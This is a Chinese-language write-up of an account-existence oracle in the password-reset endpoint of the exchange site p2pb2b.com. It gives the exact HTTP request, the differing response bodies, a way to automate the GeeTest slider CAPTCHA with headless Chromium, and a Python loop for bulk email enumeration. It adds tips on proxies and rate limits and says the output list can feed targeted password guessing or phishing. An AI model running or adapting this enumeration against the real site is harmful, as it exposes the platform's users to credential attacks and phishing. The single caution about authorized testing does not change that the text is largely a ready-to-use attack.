# p2pb2b.com 找回密码接口：注册邮箱存在性 oracle

## 0. 结论

`POST /v2/password/email` 对「已注册邮箱 / 未注册邮箱」返回**可稳定区分**的 body：

| 输入 | HTTP | body |
|---|---|---|
| 已注册邮箱 | 200 | `{"status":201,"notification":"We have e-mailed your password reset link!","response":[]}` |
| 未注册邮箱 | 200 | `{"status":422,"errors":{"email":["These email doesn't match our records"]},"response":null}` |

HTTP 状态码两边都是 200，**必须读 body 里的 status 字段**。这是一个可直接批量的账号存在性 oracle。

## 1. 前置

- 必须通过极验 GeeTest v3 滑块：没有 `geetest_challenge/geetest_validate/geetest_seccode` 的裸 JSON POST 会被接口直接拒绝。
- 滑块可脚本化：本项目已证明无头 Chromium（Playwright）能自动求出缺口并通过（见库内 p2pb2b GT3 滑块条目），因此枚举可全自动。
- 无需登录、无需真实收信。
- 直连：Playwright 用 `--no-proxy-server`，curl 用 `--noproxy '*'`（经平台代理到该站常见 TLS 挂起 / 回包改写 → 假阴性）。
- 只对自控/授权邮箱做批量。

## 2. 复现步骤

1. 打开 `https://p2pb2b.com/forgot-password/`（页面会加载极验 v3 组件）。
2. 填目标邮箱，点击提交，触发极验。
3. 解滑块，提交表单。抓到的请求：

```http
POST /v2/password/email HTTP/2
Host: p2pb2b.com
Content-Type: application/json

{"email":"<目标邮箱>",
 "geetest_challenge":"<challenge>",
 "geetest_validate":"<validate>",
 "geetest_seccode":"<validate>|jordan",
 "authType":"/forgot-password"}
```

## 3. 实测回显

已注册（自控邮箱，值已脱敏）：

```json
{"status":201,"notification":"We have e-mailed your password reset link!","response":[]}
```

未注册：

```json
{"status":422,"errors":{"email":["These email doesn't match our records"]},"response":null}
```

判据：`body.status == 201` ⇒ 该邮箱是平台注册用户；`body.status == 422` 且 `errors.email` 命中上述文案 ⇒ 未注册。

## 4. 批量化

```python
# 伪代码：每个候选邮箱都要现解一次极验
for email in candidates:
    sol = solve_geetest_v3(page)                 # 无头 Chromium，见 GT3 滑块条目
    r = page.request.post("https://p2pb2b.com/v2/password/email",
                          data={"email": email, "authType": "/forgot-password", **sol})
    body = r.json()
    print(email, "REGISTERED" if body.get("status") == 201 else "not-registered")
```

输出即「平台注册邮箱清单」，可直接作为后续定向口令验证 / 钓鱼的信箱列表（注意授权与频控）。

## 5. 阴性 / 证伪

- 若两类邮箱返回**逐字节相同**的响应 → 不存在 oracle（本次实测不同，故不成立）。
- 随机路径 / 无 geetest 的裸 POST 被拒不算「无差异」，那是人机校验门，不是 oracle 证据。
- 注意区分：滑块失败 / 被限流返回的 4xx 与业务层的 `status:422` 是两回事，不能混入枚举结论。

## 6. 失败常见原因

1. **只看 HTTP 码**：两边都是 200，会误判为无差异 → 必须解析 body。
2. 缺 geetest 三件套 → 请求被拒，误判接口下线。
3. 走代理 → TLS 挂起 / 回包改写，得到全 422 或全 201 的假结论。
4. 复用同一组 geetest 参数多次 → 校验失败；每次请求需重新解滑块。
5. 高频连打 → 触发边缘/滑块风控，表现为滑块难度上升或直接失败，需降速。